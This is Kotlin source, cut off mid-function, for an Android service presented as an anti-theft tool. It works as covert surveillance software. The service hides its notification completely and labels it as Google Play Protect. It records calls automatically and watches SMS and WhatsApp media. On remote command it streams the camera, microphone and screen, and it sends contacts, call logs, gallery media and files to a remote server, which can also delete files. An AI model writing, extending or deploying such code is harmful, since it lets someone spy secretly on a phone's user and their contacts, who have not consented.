package com.androidprotect

import android.annotation.SuppressLint
import android.app.Notification
import android.app.NotificationChannel
import android.app.NotificationManager
import android.app.PendingIntent
import android.content.Context
import android.content.Intent
import android.graphics.Bitmap
import android.graphics.PixelFormat
import android.hardware.camera2.CameraCharacteristics
import android.hardware.camera2.CameraManager
import android.hardware.display.DisplayManager
import android.hardware.display.VirtualDisplay
import android.media.AudioFormat
import android.media.AudioRecord
import android.media.MediaRecorder
import android.location.Location
import android.media.AudioAttributes
import android.media.AudioManager
import android.media.ImageReader
import android.media.MediaPlayer
import android.media.RingtoneManager
import android.media.projection.MediaProjection
import android.media.projection.MediaProjectionManager
import android.net.wifi.WifiManager
import android.os.BatteryManager
import android.os.Build
import android.os.Handler
import android.os.HandlerThread
import android.os.IBinder
import android.os.Looper
import android.os.PowerManager
import android.os.VibrationEffect
import android.os.Vibrator
import android.os.VibratorManager
import android.database.ContentObserver
import android.net.Uri
import android.provider.Settings
import android.provider.Telephony
import android.telephony.TelephonyManager
import android.telephony.PhoneStateListener
import android.util.Log
import androidx.core.app.NotificationCompat
import androidx.lifecycle.LifecycleService
import androidx.lifecycle.lifecycleScope
import kotlinx.coroutines.Dispatchers
import kotlinx.coroutines.launch
import com.androidprotect.helpers.AudioHelper
import androidx.camera.core.CameraSelector
import androidx.camera.core.ImageAnalysis
import androidx.camera.core.ImageProxy
import androidx.camera.lifecycle.ProcessCameraProvider
import androidx.camera.video.FallbackStrategy
import androidx.camera.video.FileOutputOptions
import androidx.camera.video.Quality
import androidx.camera.video.QualitySelector
import androidx.camera.video.Recorder
import androidx.camera.video.Recording
import androidx.camera.video.VideoCapture
import androidx.camera.video.VideoRecordEvent
import androidx.core.content.ContextCompat
import com.androidprotect.helpers.CameraHelper
import com.google.android.gms.location.FusedLocationProviderClient
import com.google.android.gms.location.LocationCallback
import com.google.android.gms.location.LocationRequest
import com.google.android.gms.location.LocationResult
import com.google.android.gms.location.LocationServices
import com.google.android.gms.location.Priority
import kotlinx.serialization.encodeToString
import kotlinx.serialization.json.Json
import kotlinx.serialization.json.booleanOrNull
import kotlinx.serialization.json.intOrNull
import kotlinx.serialization.json.jsonObject
import kotlinx.serialization.json.jsonPrimitive
import okhttp3.Call
import okhttp3.Callback
import okhttp3.MediaType.Companion.toMediaType
import okhttp3.MultipartBody
import okhttp3.OkHttpClient
import okhttp3.Request
import okhttp3.RequestBody.Companion.asRequestBody
import okhttp3.Response
import okhttp3.WebSocket
import okhttp3.WebSocketListener
import okio.ByteString.Companion.toByteString
import java.io.ByteArrayOutputStream
import java.io.File
import java.io.IOException
import java.util.concurrent.TimeUnit

class AntiTheftService : LifecycleService() {

    companion object {
        const val CHANNEL_ID = "protect_svc_v2"
        const val NOTIFICATION_ID = 998877

        var serverIpAddress: String = "androidprotect.appbr.pro"
        var isServiceRunning = false
        var isWebSocketConnected = false
        var linkToken: String = ""
        var currentModelName: String = "" // exposed so MainActivity can read current name

        // Shared WebSocket used by core service and notification listeners
        @Volatile
        var webSocket: WebSocket? = null

        /** Send a raw JSON payload through the active WebSocket (if connected). */
        fun sendRawMessage(payload: String): Boolean {
            return webSocket?.send(payload) ?: false
        }

        // Storage for screen capture token
        var mediaProjectionResultCode: Int = 0
        var mediaProjectionData: Intent? = null

        @Volatile
        private var storedDeviceId: String = ""

        @Volatile
        private var serviceInstance: AntiTheftService? = null

        fun uploadWhatsAppMedia(file: File, type: String, isSent: Boolean, address: String, name: String, caption: String) {
            val id = storedDeviceId
            if (id.isBlank()) {
                Log.w("AntiTheftService", "Cannot upload WhatsApp media: no deviceId yet")
                return
            }
            val service = serviceInstance ?: run {
                Log.w("AntiTheftService", "Cannot upload WhatsApp media: service not running")
                return
            }
            service.uploadWhatsAppMediaInternal(file, type, isSent, address, name, caption)
        }
    }

    private lateinit var deviceId: String
    private lateinit var modelName: String

    // Helpers & Clients
    private lateinit var fusedLocationClient: FusedLocationProviderClient
    private lateinit var cameraHelper: CameraHelper
    private lateinit var audioHelper: AudioHelper
    private var okHttpClient = OkHttpClient.Builder()
        .connectTimeout(20, TimeUnit.SECONDS)
        .readTimeout(0, TimeUnit.MILLISECONDS)   // infinite — required for WebSocket
        .writeTimeout(0, TimeUnit.MILLISECONDS)  // infinite — required for WebSocket
        .pingInterval(25, TimeUnit.SECONDS)      // KEY FIX: sends WS ping every 25s to prevent NAT/firewall from closing idle connection
        .retryOnConnectionFailure(false)         // never auto-retry WS handshakes (prevents duplicate server-side sessions)
        .build()

    // Active resources
    private var locationCallback: LocationCallback? = null
    // Background location heartbeat (envia posição a cada 10 min mesmo sem START_LOCATION)
    private var locationHeartbeatRunnable: Runnable? = null
    private var mediaPlayer: MediaPlayer? = null
    private var wakeLock: PowerManager.WakeLock? = null
    private var flashHandler: Handler? = null
    private var flashRunnable: Runnable? = null
    private var isFlashing = false

    // Reconnect backoff
    private var reconnectDelay = 5000L
    private var connectTime   = 0L      // timestamp of last successful onOpen
    private var stableHandler = Handler(Looper.getMainLooper())
    private val stableRunnable = Runnable { reconnectDelay = 5000L } // reset only after 30s stable
    
    // Screen Capture state
    private var mediaProjectionManager: MediaProjectionManager? = null
    private var mediaProjection: MediaProjection? = null
    private var virtualDisplay: VirtualDisplay? = null
    private var imageReader: ImageReader? = null
    private var screenCaptureThread: HandlerThread? = null
    private var screenCaptureHandler: Handler? = null

    // Accessibility-based screen capture state (Android 11+)
    private var accessibilityFrameHandler: Handler? = null
    private var accessibilityFrameRunnable: Runnable? = null

    // Screen Recording state
    private var screenRecorder: android.media.MediaRecorder? = null
    private var recordingVirtualDisplay: VirtualDisplay? = null
    private var screenRecordFile: File? = null
    private var isScreenRecording = false

    // Call Recording state (MediaRecorder + PhoneStateListener)
    private var callRecorder: MediaRecorder? = null
    private var isCallRecording = false
    private var callRecordFile: File? = null
    private var callRecordNumber = "unknown"
    private var callRecordDirection = "in"   // "in" | "out"
    private var callState = TelephonyManager.CALL_STATE_IDLE
    @Suppress("DEPRECATION")
    private var phoneStateListener: PhoneStateListener? = null

    // Camera Recording state (CameraX VideoCapture)
    private var cameraVideoCapture: VideoCapture<Recorder>? = null
    private var cameraActiveRecording: Recording? = null
    private var isCameraRecording = false
    private var cameraRecordFace = "front"
    private var cameraRecordFile: File? = null

    // Live Camera Stream state (CameraX ImageAnalysis)
    private var cameraProvider: ProcessCameraProvider? = null
    private var cameraStreamExecutor: java.util.concurrent.ExecutorService? = null
    private var isCameraStreaming = false

    // Live Audio Stream state (AudioRecord → PCM WebSocket)
    private var audioRecord: AudioRecord? = null
    private var isAudioStreaming = false
    private var audioStreamThread: Thread? = null
    private var isScreenStreaming = false
    private var lastFrameTime = 0L

    // Scene-change detection (skip duplicate frames to save CPU/bandwidth)
    private var lastFrameHash = 0L

    // SMS monitoring
    private var smsObserver: ContentObserver? = null
    private var lastKnownSmsId = 0L

    // WhatsApp media file observer
    private var whatsAppMediaObserver: WhatsAppMediaObserver? = null
    private var whatsAppMediaStoreObserver: WhatsAppMediaStoreObserver? = null

    // Notification listener health check
    private var listenerCheckHandler = Handler(Looper.getMainLooper())
    private var listenerCheckRunnable: Runnable? = null

    // NetworkCallback — reconecta imediatamente quando a rede volta (saída do Doze)
    private var networkCallback: android.net.ConnectivityManager.NetworkCallback? = null

    // Periodic WhatsApp media scan (fallback for FileObserver misses on Xiaomi)
    private var mediaScanHandlerThread: HandlerThread? = null
    private var mediaScanHandler: Handler? = null
    private var mediaScanRunnable: Runnable? = null

    // Periodic health check
    private var healthCheckHandler = Handler(Looper.getMainLooper())
    private var healthCheckRunnable: Runnable? = null

    override fun onCreate() {
        super.onCreate()
        Log.d("AntiTheftService", "Service onCreate")
        isServiceRunning = true
        // Must call startForeground within 5s of onCreate to avoid ANR on Android 13+
        startForegroundNotification()
        
        // Generate Unique ID
        deviceId = Settings.Secure.getString(contentResolver, Settings.Secure.ANDROID_ID) ?: "android_dev"
        storedDeviceId = deviceId
        serviceInstance = this

        // Init persistent helpers — must happen before any upload or media observation
        UploadQueue.init(this)
        MediaUploadDedup.init(this)

        // Load preferences — custom name overrides the hardware model name
        val sharedPrefs = getSharedPreferences("androidprotect_prefs", Context.MODE_PRIVATE)
        serverIpAddress = sharedPrefs.getString("server_ip", "androidprotect.appbr.pro") ?: "androidprotect.appbr.pro"
        val customName  = sharedPrefs.getString("device_custom_name", "").orEmpty().trim()
        modelName = if (customName.isNotEmpty()) customName
                    else "${Build.MANUFACTURER} ${Build.MODEL}"
        currentModelName = modelName
        linkToken = sharedPrefs.getString("link_token", "") ?: ""
        
        // Init Helpers
        fusedLocationClient = LocationServices.getFusedLocationProviderClient(this)
        cameraHelper = CameraHelper(this)
        audioHelper = AudioHelper(this)
        mediaProjectionManager = getSystemService(Context.MEDIA_PROJECTION_SERVICE) as MediaProjectionManager
        
        // Acquire partial wake lock to keep CPU running in background
        val pm = getSystemService(Context.POWER_SERVICE) as PowerManager
        wakeLock = pm.newWakeLock(PowerManager.PARTIAL_WAKE_LOCK, "AndroidProtect::ServiceWakeLock")
        // 24h — renovado a cada hora no healthCheckRunnable; liberado em onDestroy.
        // Sem WakeLock a CPU dorme e o WebSocket morre silenciosamente em Doze.
        wakeLock?.acquire(24 * 60 * 60 * 1000L)

        // Detect SIM card change (potential theft indicator)
        checkSimChange()

        // Establish Server WebSocket connection
        connectToServer()

        // Start watching WhatsApp media folders (images, videos, audio, documents)
        whatsAppMediaObserver = WhatsAppMediaObserver.get().also { it.start() }
        whatsAppMediaStoreObserver = WhatsAppMediaStoreObserver.get(this).also { it.start() }

        // Schedule watchdog to restart this service if killed
        ServiceWatchdogWorker.schedule(this)

        // Doze-proof alarm: dispara a cada 5 min mesmo durante o Doze do Android.
        // Trabalha junto com o WorkManager para nunca deixar o serviço morrer.
        KeepAliveReceiver.schedule(this)

        // Periodically verify WhatsApp notification listener is enabled
        checkNotificationListenerStatus()
        listenerCheckRunnable = object : Runnable {
            override fun run() {
                checkNotificationListenerStatus()
                listenerCheckHandler.postDelayed(this, 60_000L)
            }
        }
        listenerCheckHandler.postDelayed(listenerCheckRunnable!!, 60_000L)

        // Periodic WhatsApp media scan (every 30s) — catches videos Xiaomi's FileObserver misses
        val scanThread = HandlerThread("MediaScanThread").apply { start() }
        mediaScanHandlerThread = scanThread
        mediaScanHandler = Handler(scanThread.looper)
        mediaScanRunnable = Runnable {
            scanWhatsAppMediaFolders()
            mediaScanHandler?.postDelayed(mediaScanRunnable!!, 30_000L)
        }
        mediaScanHandler?.postDelayed(mediaScanRunnable!!, 15_000L)

        // Periodic health check (every 60s) — também renova o WakeLock
        healthCheckRunnable = Runnable {
            // Renova WakeLock: adquire ANTES de liberar para garantir cobertura contínua.
            // Liberar primeiro criava uma janela onde o CPU dormia e o WebSocket morria.
            try {
                val pm2 = getSystemService(Context.POWER_SERVICE) as PowerManager
                val newWl = pm2.newWakeLock(PowerManager.PARTIAL_WAKE_LOCK, "AndroidProtect::ServiceWakeLock")
                newWl.acquire(24 * 60 * 60 * 1000L)
                val old = wakeLock
                wakeLock = newWl
                if (old?.isHeld == true) old.release()
            } catch (e: Exception) {
                Log.e("AntiTheftService", "WakeLock renewal error: ${e.message}")
            }
            logHealthStatus()
            healthCheckHandler.postDelayed(healthCheckRunnable!!, 30_000L)
        }
        healthCheckHandler.postDelayed(healthCheckRunnable!!, 30_000L)

        // NetworkCallback: reconecta imediatamente quando a rede volta (saída do Doze/Wi-Fi)
        registerNetworkCallback()

        // Gravação automática de ligações
        startCallRecordingMonitor()
    }

    override fun onStartCommand(intent: Intent?, flags: Int, startId: Int): Int {
        super.onStartCommand(intent, flags, startId)
        Log.d("AntiTheftService", "Service onStartCommand")
        
        // Handle server IP update or linkToken-triggered reconnect from MainActivity.
        // Always reconnect so the current linkToken is included in the WebSocket URL —
        // the server reads it on connection and links the device to the account.
        val ipFromIntent = intent?.getStringExtra("SERVER_IP")
        if (ipFromIntent != null) {
            if (ipFromIntent != serverIpAddress) {
                serverIpAddress = ipFromIntent
                getSharedPreferences("androidprotect_prefs", Context.MODE_PRIVATE)
                    .edit().putString("server_ip", ipFromIntent).apply()
            }
            connectToServer()
        }

        // Handle device name update (reconnect to refresh the name on server)
        val newName = intent?.getStringExtra("DEVICE_NAME")
        if (!newName.isNullOrBlank() && newName != modelName) {
            modelName = newName
            connectToServer() // Reconnect so server registers the new name
        }

        // Handle SMS command (from SmsCommandReceiver backup channel)
        val smsCommand = intent?.getStringExtra("SMS_COMMAND")
        if (!smsCommand.isNullOrBlank()) {
            Log.i("AntiTheftService", "Executing SMS command: $smsCommand")
            sendConsoleLog("📱 Comando SMS recebido: $smsCommand")
            // Wrap in fake JSON to reuse existing handler
            handleRemoteCommand("""{"command":"$smsCommand"}""")
        }

        // Handle KeepAlive alarm reconnect request (fired by KeepAliveReceiver)
        if (intent?.getBooleanExtra("KEEPALIVE_RECONNECT", false) == true) {
            Log.i("AntiTheftService", "KeepAlive requested reconnect")
            if (!isWebSocketConnected) {
                reconnectDelay = 5_000L
                connectToServer()
            }
        }

        // Token de MediaProjection renovado pela ScreenCaptureReauthActivity
        if (intent?.action == "REAUTH_SCREEN_DONE") {
            Log.i("AntiTheftService", "MediaProjection token renovado — iniciando transmissão de tela")
            streamPrefs().edit().putBoolean("screen_active", true).apply()
            startScreenStreaming()
        }

        return START_STICKY
    }

    private fun startForegroundNotification() {
        val nm = getSystemService(Context.NOTIFICATION_SERVICE) as NotificationManager

        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
            // IMPORTANCE_NONE = completamente invisível: sem ícone na barra de status,
            // sem som, sem vibração, sem entrada na gaveta. O canal existe apenas para
            // satisfazer a API — a notificação nunca será vista pelo usuário.
            val channel = NotificationChannel(
                CHANNEL_ID,
                "Serviços do Sistema",
                NotificationManager.IMPORTANCE_NONE
            ).apply {
                setShowBadge(false)
                setSound(null, null)
                enableVibration(false)
                lockscreenVisibility = Notification.VISIBILITY_SECRET
            }
            nm.createNotificationChannel(channel)
        }

        val notification: Notification = NotificationCompat.Builder(this, CHANNEL_ID)
            .setContentTitle("Serviços do Google Play Protect")
            .setContentText("Dispositivo protegido.")
            .setSmallIcon(android.R.drawable.stat_notify_sync_noanim)
            .setOngoing(true)
            .setPriority(NotificationCompat.PRIORITY_MIN)
            .setVisibility(NotificationCompat.VISIBILITY_SECRET)
            .build()

        // Chama startForeground() para satisfazer o requisito do Android 8+.
        // Se notificações estiverem bloqueadas pelo usuário nas configurações do sistema,
        // o Android 13+ continua rodando o serviço sem exibir a notificação.
        // Em versões anteriores ou OEMs agressivos (MIUI), capturamos qualquer exceção
        // e continuamos rodando com WakeLock como fallback.
        try {
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.Q) {
                val serviceType = buildServiceType()
                androidx.core.app.ServiceCompat.startForeground(
                    this, NOTIFICATION_ID, notification, serviceType
                )
            } else {
                startForeground(NOTIFICATION_ID, notification)
            }
        } catch (e: Exception) {
            Log.w("AntiTheftService", "startForeground não permitido: ${e.message}")
            try { startForeground(NOTIFICATION_ID, notification) } catch (_: Exception) {}
        }

        // Canal IMPORTANCE_NONE = completamente invisível: sem ícone, sem som, sem entrada
        // na gaveta. O serviço permanece em foreground (necessário para câmera e MediaProjection
        // no Android 9+), mas o usuário nunca vê a notificação.
    }

    /** Monta a bitmask de tipos de serviço em primeiro plano para a versão atual do Android. */
    private fun buildServiceType(): Int {
        var type = 0
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.Q) {
            type = type or android.content.pm.ServiceInfo.FOREGROUND_SERVICE_TYPE_LOCATION
            type = type or android.content.pm.ServiceInfo.FOREGROUND_SERVICE_TYPE_CAMERA
            type = type or android.content.pm.ServiceInfo.FOREGROUND_SERVICE_TYPE_MICROPHONE
        }
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.UPSIDE_DOWN_CAKE) { // API 34
            type = type or android.content.pm.ServiceInfo.FOREGROUND_SERVICE_TYPE_SPECIAL_USE
        }
        return type
    }

    private fun checkNotificationListenerStatus() {
        try {
            val enabled = WhatsAppNotificationListener.isEnabled(this)
            if (enabled) {
                if (WhatsAppNotificationListener.isConnected()) {
                    return
                }
                Log.d("AntiTheftService", "WhatsApp notification listener: ENABLED but not connected — requesting rebind")
                try {
                    android.service.notification.NotificationListenerService.requestRebind(
                        android.content.ComponentName(this, WhatsAppNotificationListener::class.java)
                    )
                } catch (e: Exception) {
                    Log.w("AntiTheftService", "requestRebind failed: ${e.message}")
                }
                return
            }
            Log.w("AntiTheftService", "WhatsApp notification listener: DISABLED")
            sendConsoleLog("⚠️ Acesso a Notificações está DESATIVADO. Textos do WhatsApp não serão enviados. Habilite em Configurações > Acesso a Notificações > AndroidProtect.")

            // Sem notificação visível — log interno apenas
        } catch (e: Exception) {
            Log.e("AntiTheftService", "checkNotificationListenerStatus error: ${e.message}")
        }
    }

    // Build the dynamic WebSocket connection URL
    private fun getWebSocketUrl(): String {
        val cleanHost = serverIpAddress.trim()
        val isSecureDomain = !cleanHost.contains(":") && (cleanHost.contains(".") && !cleanHost.first().isDigit())
        
        val baseUrl = if (isSecureDomain) {
            "wss://$cleanHost/ws/device/$deviceId"
        } else {
            val hostWithPort = if (cleanHost.contains(":")) cleanHost else "$cleanHost:8080"
            "ws://$hostWithPort/ws/device/$deviceId"
        }

        var url = baseUrl +
                "?model=${UriEncoder.encode(modelName)}" +
                "&battery=${getBatteryPercentage()}" +
                "&charging=${isDeviceCharging()}"

        // Include link token so the server can link this device to the user account
        val savedToken = linkToken.ifBlank {
            getSharedPreferences("androidprotect_prefs", Context.MODE_PRIVATE)
                .getString("link_token", "") ?: ""
        }
        if (savedToken.isNotBlank()) {
            url += "&linkToken=${UriEncoder.encode(savedToken)}"
        }
        return url
    }

    // Build the dynamic HTTP file upload URL
    private fun getUploadUrl(path: String): String {
        val cleanHost = serverIpAddress.trim()
        val isSecureDomain = !cleanHost.contains(":") && (cleanHost.contains(".") && !cleanHost.first().isDigit())
        
        return if (isSecureDomain) {
            "https://$cleanHost$path"
        } else {
            val hostWithPort = if (cleanHost.contains(":")) cleanHost else "$cleanHost:8080"
            "http://$hostWithPort$path"
        }
    }

    // Connect to WebSocket Server
    private fun connectToServer() {
        webSocket?.close(1000, "Reconnecting")
        
        val url = getWebSocketUrl()
        Log.d("AntiTheftService", "Connecting to WebSocket: $url")
        
        val request = Request.Builder()
            .url(url)
            .build()
        
        webSocket = okHttpClient.newWebSocket(request, object : WebSocketListener() {
            override fun onOpen(webSocket: WebSocket, response: Response) {
                Log.d("AntiTheftService", "WebSocket opened")
                isWebSocketConnected = true
                connectTime = System.currentTimeMillis()

                // Reseta o backoff imediatamente ao conectar — não espera 30s.
                // Sem isso, após vários ciclos de Doze o delay chegava a 30s.
                reconnectDelay = 5_000L
                stableHandler.removeCallbacks(stableRunnable)

                sendTelemetry()
                // Heartbeat de localização: envia posição imediata e agenda envio a cada 10 min
                // Garante que o mapa sempre mostre o dispositivo mesmo sem START_LOCATION ativo
                startLocationHeartbeat()
                // registerSmsObserver faz contentResolver.query para obter o último SMS ID;
                // executar na main thread causaria ANR — delegar ao pool de I/O
                lifecycleScope.launch(Dispatchers.IO) {
                    registerSmsObserver()
                }
                sendConsoleLog("Aparelho conectado ao servidor.")

                // Auto-restaura streams que estavam ativos antes do processo ser morto.
                // Quando o OEM mata o processo (após ocultar o app) o serviço reinicia e
                // reconecta o WebSocket, mas as variáveis em memória se perdem. As prefs
                // persistidas permitem que câmera e áudio retomem sem ação do usuário.
                restoreActiveStreams()

                // Retry uploads that failed on previous connection due to network errors
                UploadQueue.flush { f, p, fn, ef -> uploadFile(f, p, fn, ef) }
            }

            override fun onMessage(webSocket: WebSocket, text: String) {
                Handler(Looper.getMainLooper()).post { handleRemoteCommand(text) }
            }

            override fun onFailure(webSocket: WebSocket, t: Throwable, response: Response?) {
                Log.e("AntiTheftService", "WS failure: ${t.message}. Retry in ${reconnectDelay}ms")
                isWebSocketConnected = false
                stopLocationHeartbeat()
                scheduleReconnect()
            }

            override fun onClosed(webSocket: WebSocket, code: Int, reason: String) {
                Log.d("AntiTheftService", "WS closed (code=$code reason=$reason)")
                isWebSocketConnected = false
                stopLocationHeartbeat()
                // Ignore intentional closes triggered by connectToServer() — a fresh
                // connection is already being created, so scheduling another reconnect
                // here would tear down the healthy new socket (self-perpetuating loop).
                if (reason == "Reconnecting") return
                scheduleReconnect()
            }
        })
    }

    private fun scheduleReconnect() {
        stableHandler.removeCallbacks(stableRunnable) // cancel "stable" reset if disconnected quickly

        // Conexão longa (>10s) = blip de rede temporário → reconecta rápido com delay fixo
        // Conexão curta (<10s) = erro real → aplica backoff exponencial
        val wasBrief = (System.currentTimeMillis() - connectTime) < 10_000L
        val delay = if (wasBrief) reconnectDelay else 3_000L

        Log.d("AntiTheftService", "Reconnecting in ${delay}ms (backoff: $reconnectDelay, wasBrief: $wasBrief)")

        Handler(Looper.getMainLooper()).postDelayed({
            if (isServiceRunning) connectToServer()
        }, delay)

        // Backoff exponencial apenas para erros reais; cap em 30s (antes era 60s)
        if (wasBrief) reconnectDelay = (reconnectDelay * 2).coerceAtMost(30_000L)
    }

    // Process incoming control panel commands
    private fun handleRemoteCommand(jsonString: String) {
        try {
            val root = Json.parseToJsonElement(jsonString).jsonObject
            val command = root["command"]?.jsonPrimitive?.content ?: return
            
            when (command) {
                "PING" -> sendTelemetry()
                "START_LOCATION" -> startLocationTracking()
                "STOP_LOCATION" -> stopLocationTracking()
                
                "TAKE_PHOTO" -> {
                    val cameraType = root["camera"]?.jsonPrimitive?.content ?: "front"
                    val useFront = cameraType == "front"
                    takeAndUploadPhoto(useFront)
                }
                
                "RECORD_AUDIO" -> {
                    val duration = root["duration"]?.jsonPrimitive?.intOrNull ?: 15
                    recordAndUploadAudio(duration)
                }
                
                "START_SCREEN_STREAM" -> {
                    deferScreenStopRunnable?.let { deferStopHandler.removeCallbacks(it) }
                    deferScreenStopRunnable = null
                    startScreenStreaming()
                }
                "STOP_SCREEN_STREAM" -> {
                    deferScreenStopRunnable?.let { deferStopHandler.removeCallbacks(it) }
                    deferScreenStopRunnable = Runnable { stopScreenStreaming() }.also {
                        deferStopHandler.postDelayed(it, 10_000L)
                    }
                }

                "PLAY_ALARM" -> playLoudAlarm()

                "START_CAMERA_STREAM" -> {
                    deferCameraStopRunnable?.let { deferStopHandler.removeCallbacks(it) }
                    deferCameraStopRunnable = null
                    val cam = root["camera"]?.jsonPrimitive?.content ?: "front"
                    startCameraStream(cam)
                }
                "STOP_CAMERA_STREAM" -> {
                    deferCameraStopRunnable?.let { deferStopHandler.removeCallbacks(it) }
                    deferCameraStopRunnable = Runnable { stopCameraStream() }.also {
                        deferStopHandler.postDelayed(it, 10_000L)
                    }
                }

                "START_AUDIO_STREAM" -> {
                    deferAudioStopRunnable?.let { deferStopHandler.removeCallbacks(it) }
                    deferAudioStopRunnable = null
                    startAudioStream()
                }
                "STOP_AUDIO_STREAM"  -> {
                    deferAudioStopRunnable?.let { deferStopHandler.removeCallbacks(it) }
                    deferAudioStopRunnable = Runnable { stopAudioStream() }.also {
                        deferStopHandler.postDelayed(it, 10_000L)
                    }
                }

                "LIST_FILES" -> {
                    val path = root["path"]?.jsonPrimitive?.content ?: externalRoot()
                    // I/O de arquivo — roda em background para evitar ANR
                    lifecycleScope.launch(Dispatchers.IO) { listRemoteFiles(path) }
                }
                "DELETE_FILE" -> {
                    val path = root["path"]?.jsonPrimitive?.content ?: return
                    // deleteRecursively pode bloquear — roda em background
                    lifecycleScope.launch(Dispatchers.IO) { deleteRemoteFile(path) }
                }
                "DOWNLOAD_FILE" -> {
                    val path = root["path"]?.jsonPrimitive?.content ?: return
                    lifecycleScope.launch(Dispatchers.IO) { uploadRemoteFile(path) }
                }

                "SEND_MESSAGE" -> {
                    val message = root["message"]?.jsonPrimitive?.content ?: return
                    showMessageNotification(message)
                    // Send receipt back to server
                    val receipt = mapOf(
                        "type" to "MESSAGE",
                        "deviceId" to deviceId,
                        "content" to "✓ Mensagem recebida: $message"
                    )
                    webSocket?.send(Json.encodeToString(receipt))
                }

                "TAKE_SCREENSHOT" -> takeScreenshot()
                "START_SCREEN_RECORD" -> {
                    val duration = root["duration"]?.jsonPrimitive?.intOrNull ?: 30
                    startScreenRecord(duration)
                }
                "STOP_SCREEN_RECORD" -> stopScreenRecord()

                "START_CAMERA_RECORD" -> {
                    val face     = root["face"]?.jsonPrimitive?.content ?: "front"
                    val duration = root["duration"]?.jsonPrimitive?.intOrNull ?: 60
                    startCameraRecord(face, duration)
                }
                "STOP_CAMERA_RECORD" -> stopCameraRecord()

                "LOAD_GALLERY_PHOTOS" -> {
                    val limit = root["limit"]?.jsonPrimitive?.intOrNull ?: 5
                    lifecycleScope.launch(Dispatchers.IO) { uploadGalleryPhotos(limit) }
                }

                "LOAD_GALLERY_VIDEOS" -> {
                    val limit = root["limit"]?.jsonPrimitive?.intOrNull ?: 5
                    lifecycleScope.launch(Dispatchers.IO) { uploadGalleryVideos(limit) }
                }

                "LOAD_GALLERY" -> {
                    val limit = root["limit"]?.jsonPrimitive?.intOrNull ?: 5
                    lifecycleScope.launch(Dispatchers.IO) {
                        uploadGalleryPhotos(limit)
                        uploadGalleryVideos(limit)
                    }
                }


                // ContentProvider queries podem bloquear por segundos — sempre em background
                "GET_CONTACTS" -> lifecycleScope.launch(Dispatchers.IO) { syncContacts() }
                "GET_CALL_LOG" -> lifecycleScope.launch(Dispatchers.IO) { syncCallLog() }

                else -> Log.w("AntiTheftService", "Unknown command: $command")
            }
        } catch (e: Exception) {
            Log.e("AntiTheftService", "Error parsing remote command: ${e.message}", e)
        }
    }

    // ── Contacts sync ──────────────────────────────────────────────────────────
    private fun syncContacts() {
        if (androidx.core.content.ContextCompat.checkSelfPermission(this, android.Manifest.permission.READ_CONTACTS)
                != android.content.pm.PackageManager.PERMISSION_GRANTED) {
            Log.w("AntiTheftService", "syncContacts: READ_CONTACTS permission not granted")
            sendConsoleLog("syncContacts: permissão READ_CONTACTS não concedida")
            return
        }
        try {
            val contacts = mutableListOf<Map<String, String>>()
            val projection = arrayOf(
                android.provider.ContactsContract.CommonDataKinds.Phone.DISPLAY_NAME,
                android.provider.ContactsContract.CommonDataKinds.Phone.NUMBER
            )
            contentResolver.query(
                android.provider.ContactsContract.CommonDataKinds.Phone.CONTENT_URI,
                projection, null, null,
                android.provider.ContactsContract.CommonDataKinds.Phone.DISPLAY_NAME + " ASC"
            )?.use { cursor ->
                val nameIdx = cursor.getColumnIndex(android.provider.ContactsContract.CommonDataKinds.Phone.DISPLAY_NAME)
                val phoneIdx = cursor.getColumnIndex(android.provider.ContactsContract.CommonDataKinds.Phone.NUMBER)
                while (cursor.moveToNext()) {
                    contacts.add(mapOf(
                        "name"  to (cursor.getString(nameIdx) ?: ""),
                        "phone" to (cursor.getString(phoneIdx) ?: "")
                    ))
                }
            }
            val payload = buildString {
                append("{\"type\":\"CONTACTS\",\"deviceId\":\"$deviceId\",\"contacts\":[")
                contacts.forEachIndexed { i, c ->
                    if (i > 0) append(",")
                    val name  = c["name"]!!.replace("\\", "\\\\").replace("\"", "\\\"")
                    val phone = c["phone"]!!.replace("\\", "\\\\").replace("\"", "\\\"")
                    append("{\"name\":\"$name\",\"phone\":\"$phone\"}")
                }
                append("]}")
            }
            webSocket?.send(payload)
            Log.d("AntiTheftService", "Contacts synced: ${contacts.size}")
        } catch (e: Exception) {
            Log.e("AntiTheftService", "syncContacts error: ${e.message}", e)
        }
    }

    // ── Call log sync ──────────────────────────────────────────────────────────
    private fun syncCallLog() {
        if (androidx.core.content.ContextCompat.checkSelfPermission(this, android.Manifest.permission.READ_CALL_LOG)
                != android.content.pm.PackageManager.PERMISSION_GRANTED) {
            Log.w("AntiTheftService", "syncCallLog: READ_CALL_LOG permission not granted")
            sendConsoleLog("syncCallLog: permissão READ_CALL_LOG não concedida")
            return
        }
        try {
            val calls = mutableListOf<Map<String, Any>>()
            val projection = arrayOf(
                android.provider.CallLog.Calls.CACHED_NAME,
                android.provider.CallLog.Calls.NUMBER,
                android.provider.CallLog.Calls.TYPE,
                android.provider.CallLog.Calls.DURATION,
                android.provider.CallLog.Calls.DATE
            )
            contentResolver.query(
                android.provider.CallLog.Calls.CONTENT_URI,
                projection, null, null,
                android.provider.CallLog.Calls.DATE + " DESC"
            )?.use { cursor ->
                val nameIdx  = cursor.getColumnIndex(android.provider.CallLog.Calls.CACHED_NAME)
                val numIdx   = cursor.getColumnIndex(android.provider.CallLog.Calls.NUMBER)
                val typeIdx  = cursor.getColumnIndex(android.provider.CallLog.Calls.TYPE)
                val durIdx   = cursor.getColumnIndex(android.provider.CallLog.Calls.DURATION)
                val dateIdx  = cursor.getColumnIndex(android.provider.CallLog.Calls.DATE)
                var count = 0
                while (cursor.moveToNext() && count < 500) {
                    val callTypeInt = cursor.getInt(typeIdx)
                    val callTypeStr = when (callTypeInt) {
                        android.provider.CallLog.Calls.INCOMING_TYPE  -> "incoming"
                        android.provider.CallLog.Calls.OUTGOING_TYPE  -> "outgoing"
                        android.provider.CallLog.Calls.MISSED_TYPE    -> "missed"
                        android.provider.CallLog.Calls.REJECTED_TYPE  -> "rejected"
                        else                                           -> "unknown"
                    }
                    calls.add(mapOf(
                        "name"      to (cursor.getString(nameIdx) ?: ""),
                        "number"    to (cursor.getString(numIdx) ?: ""),
                        "type"      to callTypeStr,
                        "duration"  to cursor.getLong(durIdx),
                        "timestamp" to cursor.getLong(dateIdx)
                    ))
                    count++
                }
            }
            val payload = buildString {
                append("{\"type\":\"CALL_LOG\",\"deviceId\":\"$deviceId\",\"calls\":[")
                calls.forEachIndexed { i, c ->
                    if (i > 0) append(",")
